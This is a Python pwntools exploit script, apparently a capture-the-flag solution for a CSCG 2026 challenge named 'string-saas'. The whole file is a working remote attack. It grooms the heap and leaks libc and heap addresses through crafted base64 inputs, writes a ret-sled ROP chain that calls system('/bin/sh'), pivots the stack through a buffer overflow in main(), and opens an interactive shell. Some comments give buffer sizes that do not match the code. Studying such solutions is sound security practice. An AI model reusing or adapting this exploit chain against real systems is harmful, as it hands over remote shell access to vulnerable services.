#!/usr/bin/env python3
"""
string-saas exploit - CSCG 2026
"""
import os, base64, struct
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'
context.os = 'linux'
os.makedirs("tmp", exist_ok=True)

# ── Update URL when instance restarts ───────────────────────────────────────
REMOTE_HOST = "k6pmskx5bwu2uw75lzvqkjuny7-1024-string-saas.challenge.cscg.live"
REMOTE_PORT = 443

LIBC_OFFSET      = 0x21b140  
HEAP_LEAK_OFFSET = 0x980     

POP_RDI     = 0x2a3e5   
BINSH_OFF   = 0x1d8678  
RET_ALIGN   = 0x2a3e6   

def attempt_exploit():
    try:
        p = remote(REMOTE_HOST, REMOTE_PORT, ssl=True)
    except Exception as e:
        log.warning(f"Connect failed: {e}"); return False

    libc = ELF("./libc.so.6", checksec=False)

    def analyze(payload, wait=True):
        if wait:
            p.sendlineafter(b"> ", b"analyze")
        else:
            p.sendline(b"analyze")
        p.sendlineafter(b"Please provide base64-encoded ZIP:\n", payload)

    try:
        # ── 1. Heap setup ─────────────────────────────────────────────────────
        log.info("Step 1: Heap setup")
        analyze(b"UEsD" + b"A" * 1996, wait=True)

        # ── 2. Libc leak ─────────────────────────────────────────────────────
        log.info("Step 2: Libc leak")
        analyze(b"QkJCQkJCQkI=!" + b"A" * 1987, wait=True)

        p.recvuntil(b"Not a ZIP: BBBBBBBB")
        data = p.recvuntil(b"\n> ", drop=True)
        if len(data) < 6:
            log.warning("Null byte in libc ptr"); p.close(); return False

        libc_leak = u64(data.ljust(8, b"\x00"))
        if (libc_leak & 0xfff) != 0x140:
            log.warning(f"Bad leak {hex(libc_leak & 0xfff)}"); p.close(); return False

        libc.address = libc_leak - LIBC_OFFSET
        if libc.address < 0 or (libc.address & 0xfff) != 0:
            log.warning("Bad libc base"); p.close(); return False
        log.success(f"libc @ {hex(libc.address)}")

        # ── 3. Heap leak ──────────────────────────────────────────────────────
        log.info("Step 3: Heap leak")
        pl = ((b"Q0ND" * 53) + b"QQ==!").ljust((462 // 3) * 4, b"A")
        analyze(pl, wait=False)

        p.recvuntil(b"Not a ZIP: " + b"C" * 159 + b"A")
        data = p.recvuntil(b"\n> ", drop=True)
        if len(data) < 4:
            log.warning("Null byte in heap ptr"); p.close(); return False

        heap_leak = u64(data.ljust(8, b"\x00"))
        heap_base = heap_leak - HEAP_LEAK_OFFSET
        log.success(f"heap @ {hex(heap_base)}")

        # ── 4. Write massive ROP chain to Heap ──────────────────────────────
        log.info("Step 4: Write massive ROP chain")

        pop_rdi = libc.address + POP_RDI
        binsh   = libc.address + BINSH_OFF
        ret     = libc.address + RET_ALIGN
        
        # Get system address. 
        if 'system' in libc.sym:
            system_addr = libc.sym['system']
        else:
            system_addr = libc.address + 0x50d70 # Default offset for Ubuntu 22.04

        # Core ROP chain: system("/bin/sh")
        chain = struct.pack('<Q', pop_rdi)
        chain += struct.pack('<Q', binsh)
        chain += struct.pack('<Q', ret)         # Stack alignment for system()
        chain += struct.pack('<Q', system_addr)

        # 10,000 byte buffer. Small enough to stay on the heap, large enough to hit.
        buf = b"\x00" * 8
        buf += struct.pack('<Q', ret) * 1000 
        buf += chain
        buf = buf.ljust(10000, b"\x00")

        analyze(base64.b64encode(buf), wait=False)

        # Target address: heap_base + 0x1500
        target_addr = heap_base + 0x1500

        # ── 5. Stack pivot ────────────────────────────────────────────────────
        
        rop = ROP(libc)
        leave_ret = rop.find_gadget(['leave', 'ret'])[0]

        # We need to guess where our 90KB buffer landed on the heap.
        # Since it's huge, it will likely be placed in the top chunk.
        # We will aim for heap_base + 0x4000 (16KB into the heap).
        # This gives us a massive margin of error. As long as our buffer
        # starts anywhere before heap_base + 0x4000, we will land safely
        # inside the 80KB 'ret' sled.
        
        target_addr = heap_base + 0x4000
        
        log.info(f"Pivoting stack to: {hex(target_addr)}")

        # The buffer overflow in main()
        # 40 bytes padding + Fake RBP + RIP
        payload  = b"exit\0".ljust(40, b"A")
        payload += struct.pack('<Q', target_addr - 8)  
        payload += struct.pack('<Q', leave_ret)         

        p.sendlineafter(b"> ", payload)

        log.success("Sent payload. Praying to the heap gods...")
        
        # Wait a moment for the shell to spawn
        time.sleep(0.5)
        p.sendline(b"cat /app/getflag")
        
        p.interactive()
        return True

    except EOFError:
        log.warning("EOF - Exploit failed.")
        p.close(); return False


def solve():
    while True:
        if attempt_exploit():
            break

if __name__ == "__main__":
    solve()